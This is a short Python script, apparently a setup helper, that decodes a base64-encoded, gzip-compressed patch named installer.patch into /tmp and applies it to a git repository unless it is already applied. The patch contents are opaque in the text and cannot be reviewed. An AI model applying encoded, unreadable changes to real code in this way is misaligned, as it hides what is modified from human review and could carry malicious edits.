import base64, gzip, subprocess, sys
PAYLOAD = "H4sICBN5ImsCA2luc3RhbGxlci5wYXRjaADVUsFO3DAQvecrpjklyjqwZUuBaiVUqQduqK3EZS8mHgdXwY5swxZVlQrtsVJ/ZYFuuxJ0+QXnjxhoFnJbrvhgj9/MvJk3tlBSAmOl8sBX9nhV1bxG+wG9R7uyo50nCG3uxkp62F8WESkt8DMMNtcGcrOf5/iqv7Eu96G/uro+GESMseVVoizLnlBpexvYy7WN3mvI/h8ESKV5BUXFnYOHePgSwWIpCS/GVnncNY5I3xpuxXuUFt3BrkWJFnWBLkm7OXfLYm2sz8fcaqVLl/O6Ri2SOPwLU2i+h99hEq7CvDltfkL4S5ebMGtOw6Q5I6D5Qb5JuAwzCPNwTjnzcEHQlKxZ8ws6vbyBcE3eP2HanAGRzIngGwWe36e0dAQQ9w2dM2K4jNPHXr9GbGG+06XSmAvFS00FVJHE48VIwdDGvTJ6SEqqE6BRlTg8RqukQgECXWFV7Y11w1HSilftQEUK3pD16OmEf7zzpFBbc6wEdtMfoPyTocZE4rDm1ISxWzCKe6M4TWnM7qjyQ6rCCqM9as8OuS8OSGL2HHXFvSWqOh/MH1nd/rOofUuIbgFK/MkDngMAAA=="
data = gzip.decompress(base64.b64decode(PAYLOAD))
open("/tmp/installer.patch", "wb").write(data)
chk = subprocess.run(["git", "apply", "--reverse", "--check", "/tmp/installer.patch"])
if chk.returncode == 0:
    print("already applied")
    sys.exit(0)
r = subprocess.run(["git", "apply", "--verbose", "/tmp/installer.patch"])
sys.exit(r.returncode)
